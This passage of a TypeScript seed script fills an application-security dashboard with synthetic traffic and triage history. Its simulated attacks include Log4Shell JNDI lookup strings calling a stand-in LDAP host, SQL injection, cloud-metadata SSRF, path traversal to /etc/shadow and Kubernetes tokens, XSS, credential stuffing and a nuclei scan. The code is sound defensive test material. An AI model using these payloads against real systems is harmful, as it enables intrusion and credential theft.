    [4, (t) => ({ svc: co, t, method: 'POST', route: '/orders/{orderId}/refund', path: `/orders/ord_${rand.hex(10)}/refund`, status: 200, ...fromGateway(), body: { reason: 'damaged' }, ms: rand.lat(320) })],
  ];
  const fromWorker = () => ({ ip: podIp(svc.worker), ua: 'Java-http-client/17.0.10', headers: bearer });
  const paymentsRoutes: Gen[] = [
    [34, (t) => ({ svc: pay, t, method: 'POST', route: '/v1/charges', path: '/v1/charges', status: 201, ...fromWorker(), body: { amount: rand.int(1500, 24000), currency: 'usd' }, ms: rand.lat(420) })],
    [16, (t) => ({ svc: pay, t, method: 'GET', route: '/v1/charges/{chargeId}', path: `/v1/charges/ch_${alnum(14)}`, status: 200, ...fromWorker(), ms: rand.lat(30) })],
    [12, (t) => ({ svc: pay, t, method: 'GET', route: '/health', path: '/health', status: 200, ...probe(pay), ms: rand.lat(2) })],
    [4, (t) => ({ svc: pay, t, method: 'POST', route: '/v1/charges/{chargeId}/refund', path: `/v1/charges/ch_${alnum(14)}/refund`, status: 200, ...fromWorker(), body: { amount: rand.int(1500, 9000) }, ms: rand.lat(380) })],
    [3, (t) => ({ svc: pay, t, method: 'GET', route: '/debug/pprof/{profile}', path: `/debug/pprof/${rand.pick(['heap', 'profile', 'goroutine'])}`, status: 200, ip: `10.42.${rand.int(0, 2)}.${rand.int(10, 250)}`, ua: 'Go-http-client/1.1', headers: {}, ms: rand.lat(900) })],
    [8, (t) => ({ svc: pay, t, method: 'GET', route: '/metrics', path: '/metrics', status: 200, ip: `10.42.${rand.int(0, 2)}.${rand.int(10, 250)}`, ua: 'Prometheus/2.53.0', headers: {}, ms: rand.lat(6) })],
  ];
  const searchRoutes: Gen[] = [
    [
      30,
      (t) => ({
        svc: se,
        t,
        method: 'GET',
        route: '/search',
        path: '/search',
        query: `q=${term()}&limit=20`,
        status: 200,
        ip: podIp(gw),
        ua: 'Go-http-client/1.1',
        headers: {},
        scopes: rand.chance(0.35) ? [[PY_REQUESTS, 'GET'], [PY_JINJA2, 'jinja2.render']] : [[PY_REQUESTS, 'GET']],
        ms: rand.lat(60),
      }),
    ],
    [14, (t) => ({ svc: se, t, method: 'GET', route: '/suggest', path: '/suggest', query: `q=${rand.pick(['ru', 'ra', 'es', 'yo', 'de'])}`, status: 200, ip: podIp(gw), ua: 'Go-http-client/1.1', headers: {}, ms: rand.lat(12) })],
    [6, (t) => ({ svc: se, t, method: 'POST', route: '/index/images', path: '/index/images', status: 202, ip: podIp(svc.catalog), ua: 'Go-http-client/1.1', headers: {}, ms: rand.lat(240) })],
  ];

  const weighted = (gens: Gen[]): Gen[1] => {
    let x = rand.next() * gens.reduce((s, g) => s + g[0], 0);
    for (const g of gens) {
      x -= g[0];
      if (x < 0) return g[1];
    }
    return gens[gens.length - 1]![1];
  };

  const reqs: Req[] = [];
  const mix: Array<[number, Gen[]]> = [
    [320, frontendRoutes],
    [160, gatewayRoutes],
    [120, checkoutRoutes],
    [120, paymentsRoutes],
    [80, searchRoutes],
  ];
  let anchor = T - 299 * MINUTE;
  for (const [count, gens] of mix) {
    // One early request per route so the sample path of every endpoint is a legitimate one.
    for (const [, make] of gens) reqs.push(make((anchor += 7 * SECOND)));
    for (let i = 0; i < count; i++) reqs.push(weighted(gens)(T - 300 * MINUTE + rand.next() * 297 * MINUTE));
  }

  // Application errors with third-party frames (reachability evidence).
  for (const t of [T - 251 * MINUTE, T - 133 * MINUTE, T - 47 * MINUTE]) {
    reqs.push({ svc: fe, t, method: 'POST', route: '/api/cart', path: '/api/cart', status: 500, ...browser(cookie), body: { productId: sku(), quantity: 1 }, error: { type: 'TypeError', message: "Cannot read properties of undefined (reading 'price')", stack: LODASH_STACK }, ms: 14 });
  }
  for (const t of [T - 187 * MINUTE, T - 41 * MINUTE]) {
    reqs.push({ svc: gw, t, method: 'GET', route: '/api/products/{id}', path: `/api/products/${sku()}`, status: 500, ...mobileOrFrontend(), error: { type: 'runtime.Error', message: 'invalid memory address or nil pointer dereference', stack: GO_PANIC_STACK }, ms: 6 });
  }
  for (const t of [T - 222 * MINUTE, T - 96 * MINUTE, T - 18 * MINUTE]) {
    reqs.push({ svc: se, t, method: 'POST', route: '/index/images', path: '/index/images', status: 500, ip: podIp(svc.catalog), ua: 'Go-http-client/1.1', headers: {}, error: { type: 'PIL.UnidentifiedImageError', message: 'cannot identify image file <_io.BytesIO object at 0x7f9c1e2b3d10>', stack: PIL_STACK }, ms: 85 });
  }

  // 1. Log4Shell probes straight at the checkout LoadBalancer (paged, auto-blocked; in progress).
  const jndiHeader = '${jndi:ldap://192.0.2.77:1389/a}';
  const jndiAgents = [
    '${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://192.0.2.77:1389/Exploit}',
    '${jndi:ldap://192.0.2.77:1389/Basic/Command/Base64/aWQ=}',
    '${${lower:j}ndi:${lower:l}${lower:d}a${lower:p}://192.0.2.77:1389/b}',
    '${jndi:rmi://192.0.2.77:1099/c}',
    '${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//192.0.2.77:1389/d}',
    '${jndi:dns://192.0.2.77/probe}',
  ];
  jndiAgents.forEach((ua, i) =>
    reqs.push({
      svc: co,
      t: T - 52 * MINUTE + i * 23 * SECOND,
      method: 'POST',
      route: '/checkout',
      path: '/checkout',
      status: 400,
      ip: '192.0.2.77',
      ua,
      headers: { 'x-api-version': jndiHeader },
      body: { email: jndiHeader, shipping: { phone: '0' } },
      attrs: { 'server.address': CHECKOUT_LB },
      ms: 9,
    }),
  );

  // 2–3. Credential stuffing against the storefront login, then one success: account takeover.
  for (let i = 0; i < 14; i++) {
    const user = STUFFED[i % STUFFED.length]!;
    reqs.push({
      svc: fe,
      t: T - 29 * MINUTE + i * 17 * SECOND,
      method: 'POST',
      route: '/api/login',
      path: '/api/login',
      status: 401,
      ip: '203.0.113.66',
      ua: HEADLESS,
      headers: {},
      body: { email: user },
      attrs: { 'appsec.events.users.login.failure.track': true, 'appsec.events.users.login.failure.usr.login': user, 'appsec.events.users.login.failure.usr.exists': true },
      ms: rand.lat(160),
    });
  }
  reqs.push({
    svc: fe,
    t: T - 24 * MINUTE,
    method: 'POST',
    route: '/api/login',
    path: '/api/login',
    status: 200,
    ip: '203.0.113.66',
    ua: HEADLESS,
    headers: {},
    body: { email: STUFFED[5]! },
    attrs: { 'appsec.events.users.login.success.track': true, 'appsec.events.users.login.success.usr.login': STUFFED[5]! },
    ms: 210,
  });

  // 4. sqlmap against the product API (SQL injection + scanner; blocked by hand, resolved).
  const sqli = [
    "price' AND 1=1-- -",
    "price' AND 1=2-- -",
    'price) AND 5617=5617 AND (8135=8135',
    "price' UNION ALL SELECT NULL,NULL,NULL-- -",
    "price' AND SLEEP(5)-- -",
    '(SELECT 7120 FROM (SELECT(SLEEP(5)))Yqzm)',
    "price';WAITFOR DELAY '0:0:5'--",
    "price' AND EXTRACTVALUE(5734,CONCAT(0x5c,0x7171787a71,(SELECT (ELT(5734=5734,1))),0x716a6b7171))-- -",
    "price' OR 1=1#",
  ];
  for (let i = 0; i < 18; i++) {
    reqs.push({
      svc: gw,
      t: T - 104 * MINUTE + i * 40 * SECOND,
      method: 'GET',
      route: '/api/products/{id}',
      path: `/api/products/${i < 9 ? 'sku-1042' : 'sku-1187'}`,
      query: `sort=${encodeURIComponent(sqli[i % sqli.length]!)}`,
      status: 400,
      ip: '192.0.2.144',
      ua: SQLMAP,
      headers: {},
      ms: 4,
    });
  }

  // 5. SSRF through the Next.js image optimizer (the red team's pentest: marked false positive).
  [
    'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
    'http://169.254.169.254/latest/user-data',
    'http://[fd00:ec2::254]/latest/meta-data/',
    'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token',
  ].forEach((target, i) =>
    reqs.push({ svc: fe, t: T - 162 * MINUTE + i * 75 * SECOND, method: 'GET', route: '/_next/image', path: '/_next/image', query: `url=${encodeURIComponent(target)}&w=640&q=75`, status: 400, ip: '198.51.100.23', ua: FIREFOX, headers: {}, ms: 7 }),
  );

  // 6. Path traversal through the product id.
  [
    '..%2F..%2F..%2F..%2Fetc%2Fpasswd',
    '..%252F..%252F..%252Fetc%252Fpasswd',
    '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fshadow',
    '....%2F%2F....%2F%2F....%2F%2Fetc%2Fpasswd',
    '..%5C..%5C..%5Cwindows%5Cwin.ini',
    '..%2F..%2F..%2Fproc%2Fself%2Fenviron',
    '..%2F..%2F..%2Fvar%2Frun%2Fsecrets%2Fkubernetes.io%2Fserviceaccount%2Ftoken',
  ].forEach((id, i) =>
    reqs.push({ svc: gw, t: T - 232 * MINUTE + i * 37 * SECOND, method: 'GET', route: '/api/products/{id}', path: `/api/products/${id}`, status: 404, ip: '203.0.113.9', ua: 'python-requests/2.31.0', headers: {}, ms: 3 }),
  );

  // 7. Reflected XSS attempts on the search page.
  const xssReq = (t: number, payload: string): Req => ({ svc: fe, t, method: 'GET', route: '/search', path: '/search', query: `q=${encodeURIComponent(payload)}`, status: 200, ip: '198.51.100.140', ua: FIREFOX, headers: {}, ms: rand.lat(120) });
  ['<script>alert(document.cookie)</script>', '<svg/onload=alert(1)>', '<img src=x onerror=alert(1)>'].forEach((p, i) => reqs.push(xssReq(T - 68 * MINUTE + i * 41 * SECOND, p)));

  // 8. A nuclei scan: storefront 404s, Spring Boot actuators on the exposed checkout.
  const nucleiReq = (t: number, path: string): Req => ({ svc: fe, t, method: 'GET', route: null, resource: 'GET /_not-found', path, status: 404, ip: '192.0.2.150', ua: NUCLEI, headers: {}, ms: 5 });
  ['/.env', '/.env.production', '/.git/config', '/wp-login.php', '/phpmyadmin/', '/server-status'].forEach((p, i) => reqs.push(nucleiReq(T - 132 * MINUTE + i * 29 * SECOND, p)));
  reqs.push({ svc: co, t: T - 129 * MINUTE, method: 'GET', route: '/actuator/env', path: '/actuator/env', status: 200, ip: '192.0.2.150', ua: NUCLEI, headers: {}, attrs: { 'server.address': CHECKOUT_LB }, ms: 18 });
  reqs.push({ svc: co, t: T - 128 * MINUTE, method: 'GET', route: null, resource: 'GET /error', path: '/actuator/heapdump', status: 404, ip: '192.0.2.150', ua: NUCLEI, headers: {}, attrs: { 'server.address': CHECKOUT_LB }, ms: 6 });

  // 9. Password brute force against "admin", seen only in the ingress access logs.
  const MONTHS = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
  const clf = (ms: number) => {
    const d = new Date(ms);
    const p = (n: number) => String(n).padStart(2, '0');
    return `${p(d.getUTCDate())}/${MONTHS[d.getUTCMonth()]}/${d.getUTCFullYear()}:${p(d.getUTCHours())}:${p(d.getUTCMinutes())}:${p(d.getUTCSeconds())} +0000`;
  };
  const accessLogs: LogInput[] = Array.from({ length: 25 }, (_, i) => {
    const t = T - 97 * MINUTE + i * 12 * SECOND;
    return {
      timestamp: t,
      status: 'warn',
      message: `198.51.100.200 - - [${clf(t)}] "POST /api/login HTTP/1.1" 401 52 "-" "Go-http-client/1.1"`,
      service: 'web-frontend',
      host: 'k8s-node-a1',
      source: 'nginx',
      env: ENV,
      attributes: { 'usr.login': 'admin' },
      tags: { ingress: 'storefront' },
    };
  });

  const logWatermark = Number(rows<{ id: number | string | null }>(await ctx.db.execute(sql`select max(id) as id from logs`))[0]?.id ?? 0);
  const written = await writeLogs(ctx, accessLogs);
  if (written.rejected) kit.log(`App security: ${written.rejected} access logs rejected (${written.errors?.join('; ') ?? ''})`);
  reqs.sort((a, b) => a.t - b.t);
  const spans = reqs.flatMap(spansOf);
  for (let i = 0; i < spans.length; i += 500) {
    const res = await writeSpans(ctx, spans.slice(i, i + 500));
    if (res.rejected) kit.log(`App security: ${res.rejected} spans rejected (${res.errors?.join('; ') ?? ''})`);
  }
  await scanTraces(ctx, [...new Set(spans.map((s) => s.traceId))]);
  await setScanState(ctx, { spans: { ts: iso(Date.now()), traceId: '', spanId: '' }, logs: logWatermark, logsSettled: null, lastRunAt: null, lastError: null });
  await runAppsecScan(ctx, { lagMs: 0 });

  // ---------------------------------------------------------------- history and triage
  await ctx.db.execute(sql`update appsec_signals set created_at = first_seen + interval '30 seconds'`);
  await ctx.db.execute(sql`update appsec_runtime_packages set first_seen = ${iso(T - 21 * DAY)}::timestamptz`);
  await ctx.db.execute(sql`
    update appsec_denylist d set created_at = s.first_seen + interval '40 seconds', expires_at = s.first_seen + interval '40 seconds' + interval '24 hours'
    from appsec_signals s where d.signal_id = s.id and d.source = 'auto'`);

  const newer: Record<string, number> = {
    'checkout POST /orders/{orderId}/refund': T - 6 * DAY,
    'payments POST /v1/charges/{chargeId}/refund': T - 4 * DAY,
    'payments GET /debug/pprof/{profile}': T - 2 * DAY,
    'payments GET /metrics': T - 9 * DAY,
  };
  for (const e of await ctx.db.select({ service: appsecEndpoints.service, method: appsecEndpoints.method, route: appsecEndpoints.route }).from(appsecEndpoints)) {
    const key = `${e.service} ${e.method} ${e.route}`;
    if (key === 'checkout GET /actuator/env') continue;
    const first = newer[key] ?? T - (45 + (fnv(key) % 36)) * DAY;
    await ctx.db
      .update(appsecEndpoints)
      .set({ firstSeen: new Date(first) })
      .where(and(eq(appsecEndpoints.service, e.service), eq(appsecEndpoints.method, e.method), eq(appsecEndpoints.route, e.route)));
  }
  await ctx.db
    .insert(appsecEndpoints)
    .values({
      service: 'payments',
      method: 'POST',
      route: '/v1/charges/{chargeId}/capture',
      firstSeen: new Date(T - 60 * DAY),
      lastSeen: new Date(T - 41 * DAY),
      authSeen: 212,
      unauthSeen: 0,
      piiKeys: [],
      publicSeen: false,
      envs: [ENV],
      samplePath: '/v1/charges/ch_3PqLx2Kf9aZ/capture',
    })
    .onConflictDoNothing();

  const signal = async (rule: string, ip: string) => (await ctx.db.select().from(appsecSignals).where(and(eq(appsecSignals.rule, rule), eq(appsecSignals.ip, ip))))[0];
  const setSignalAt = (id: string, ms: number) => ctx.db.update(appsecSignals).set({ statusAt: new Date(ms) }).where(eq(appsecSignals.id, id));
  const findingIds = async (service: string, pkg: string) =>
    (
      await ctx.db
        .select({ id: appsecFindings.id })
        .from(appsecFindings)
        .where(and(eq(appsecFindings.kind, 'vulnerability'), eq(appsecFindings.service, service), like(appsecFindings.packageName, `%${pkg}`)))
    ).map((f) => f.id);
  const setFindingsAt = async (ids: string[], ms: number) => {
    for (const id of ids) await ctx.db.update(appsecFindings).set({ statusAt: new Date(ms), updatedAt: new Date(ms) }).where(eq(appsecFindings.id, id));
  };

  try {
    const jndi = await signal('jndi', '192.0.2.77');
    if (jndi) {
      if (jndi.alertId) {
        await ackAlert(ctx, jndi.alertId, { userId: katherine.id, via: 'web' });
        await backdateAlert(jndi.alertId, { created: jndi.firstSeen.getTime() + 35 * SECOND, acknowledged: T - 44 * MINUTE });
      }
      await updateSignal(ctx, jndi.id, { status: 'in_progress', note: 'Auto-blocked at the edge. checkout ships log4j-core 2.14.1: upgrading to 2.17.1 and closing the public LoadBalancer (SEC-2310).' }, katherine.id);
      await setSignalAt(jndi.id, T - 43 * MINUTE);
      const log4j = await findingIds('checkout', 'log4j-core');
      await updateFindings(ctx, log4j, { status: 'in_progress', assigneeId: katherine.id }, katherine.id);
      await setFindingsAt(log4j, T - 40 * MINUTE);
    }
    const ato = await signal('account_takeover', '203.0.113.66');
    if (ato?.alertId) await backdateAlert(ato.alertId, { created: ato.firstSeen.getTime() + 35 * SECOND });

    const ssrf = await signal('ssrf', '198.51.100.23');
    if (ssrf) {
      if (ssrf.alertId) await ackAlert(ctx, ssrf.alertId, { userId: alan.id, via: 'web' });
      await updateSignal(ctx, ssrf.id, { status: 'false_positive', note: 'Authorized penetration test (SEC-2291) from the red team range 198.51.100.16/28, now allowlisted.' }, alan.id);
      if (ssrf.alertId) await backdateAlert(ssrf.alertId, { created: ssrf.firstSeen.getTime() + 35 * SECOND, acknowledged: T - 153 * MINUTE, resolved: T - 140 * MINUTE });
      await setSignalAt(ssrf.id, T - 140 * MINUTE);
      const [block] = await ctx.db.select({ id: appsecDenylist.id }).from(appsecDenylist).where(eq(appsecDenylist.signalId, ssrf.id));
      if (block) await removeDenylistEntry(ctx, block.id);
      const current = await appsecSettings(ctx);
      await saveAppsecSettings(ctx, { detection: { ...current.detection, allowlist: [...current.detection.allowlist, '198.51.100.16/28'] } });
    }

    const sqlInjection = await signal('sqli', '192.0.2.144');
    const blocked = await addDenylistEntry(ctx, {
      value: '192.0.2.144',
      reason: 'sqlmap run against /api/products/{id} (SQL injection and scanner signals)',
      expiresAt: new Date(T - 85 * MINUTE + 7 * DAY),
      signalId: sqlInjection?.id ?? null,
      source: 'manual',
      userId: alan.id,
    });
    await ctx.db.update(appsecDenylist).set({ createdAt: new Date(T - 85 * MINUTE) }).where(eq(appsecDenylist.id, blocked.entry.id));
    for (const rule of ['sqli', 'scanner']) {
      const s = await signal(rule, '192.0.2.144');
      if (!s) continue;
      await updateSignal(ctx, s.id, { status: 'resolved', note: 'Blocked for 7 days. The sort parameter is now validated against an allow list (SEC-2302); no payload reached Postgres.' }, alan.id);
      await setSignalAt(s.id, T - 80 * MINUTE);
    }

    const manualBlocks: Array<{ value: string; reason: string; at: number; days: number | null; by: string }> = [
      { value: '203.0.113.128/25', reason: 'Bulletproof hosting range used for card testing against /checkout (SEC-2244)', at: T - 6 * DAY, days: null, by: grace.id },
      { value: '2001:db8:4b1d::/48', reason: 'Scraper network hammering /api/search (SEC-2270)', at: T - 3 * DAY, days: 30, by: katherine.id },
    ];
    for (const b of manualBlocks) {
      const { entry } = await addDenylistEntry(ctx, { value: b.value, reason: b.reason, expiresAt: b.days === null ? null : new Date(b.at + b.days * DAY), source: 'manual', userId: b.by });
      await ctx.db.update(appsecDenylist).set({ createdAt: new Date(b.at) }).where(eq(appsecDenylist.id, entry.id));
    }

    const spring = await findingIds('checkout', 'spring-beans');
    await updateFindings(ctx, spring, { assigneeId: alan.id }, ada.id);
    const jinja = await findingIds('search', 'jinja2');
    await updateFindings(
      ctx,
      jinja,
      {
        status: 'risk_accepted',
        reason: 'Search templates only render our own strings and never use xmlattr. Revisit with the FastAPI 0.110 upgrade.',
        until: iso(T - 5 * DAY + 60 * DAY),
      },
      grace.id,
    );
    await setFindingsAt(jinja, T - 5 * DAY);
  } catch (err) {
    kit.log(`App security: triage seed failed: ${errorText(err)}`);
  }

  await ctx.db.execute(sql`
    update appsec_findings set updated_at = coalesce(status_at, fixed_at, last_seen)
    where updated_at > ${iso(T - MINUTE)}::timestamptz`);
  const lastDigest = new Date();
  lastDigest.setHours(9, 0, 0, 0);
  while (lastDigest.getDay() !== 1 || lastDigest.getTime() > Date.now()) lastDigest.setDate(lastDigest.getDate() - 1);
  await setSetting(ctx.db, DIGEST_STATE_KEY, { lastSentAt: lastDigest.toISOString() });

  const [counts] = rows<{ open: number; critical: number; signals: number; blocked: number }>(
    await ctx.db.execute(sql`
      select
        (select count(*)::int from appsec_findings where status in ('open', 'in_progress')) as open,
        (select count(*)::int from appsec_findings where status in ('open', 'in_progress') and severity = 'critical') as critical,
        (select count(*)::int from appsec_signals) as signals,
        (select count(*)::int from appsec_denylist where expires_at is null or expires_at > now()) as blocked`),
  );

  // ---------------------------------------------------------------- live feed: the scanner keeps probing, the XSS attempts continue
  let timer: ReturnType<typeof setInterval> | undefined;
  let tick = 0;
  const live = async () => {
    tick++;
    const now = Date.now();
    const batch =
      tick % 2
        ? [nucleiReq(now, LIVE_RECON[tick % LIVE_RECON.length]!), ...(rand.chance(0.5) ? [nucleiReq(now + 800, LIVE_RECON[(tick + 3) % LIVE_RECON.length]!)] : [])]
        : [xssReq(now, rand.pick(['<img src=x onerror=alert(1)>', '"><svg/onload=confirm(document.domain)>']))];
    const res = await writeSpans(ctx, batch.flatMap(spansOf));
    if (res.rejected) kit.log(`App security live feed: ${res.errors?.join('; ') ?? 'spans rejected'}`);
  };

  return {
    lines: [
      `App security: ${counts?.open ?? 0} open findings (${counts?.critical ?? 0} critical), ${counts?.signals ?? 0} attack signals, ${counts?.blocked ?? 0} blocked IPs and ranges (${kit.baseUrl}/app-security)`,
    ],
    start: () => {
      timer = setInterval(() => {
        live().catch((err: unknown) => kit.log(`App security live feed: ${errorText(err)}`));
      }, 45 * SECOND);
      timer.unref?.();
    },
    stop: () => {
      if (timer) clearInterval(timer);
      timer = undefined;
    },
  };
};
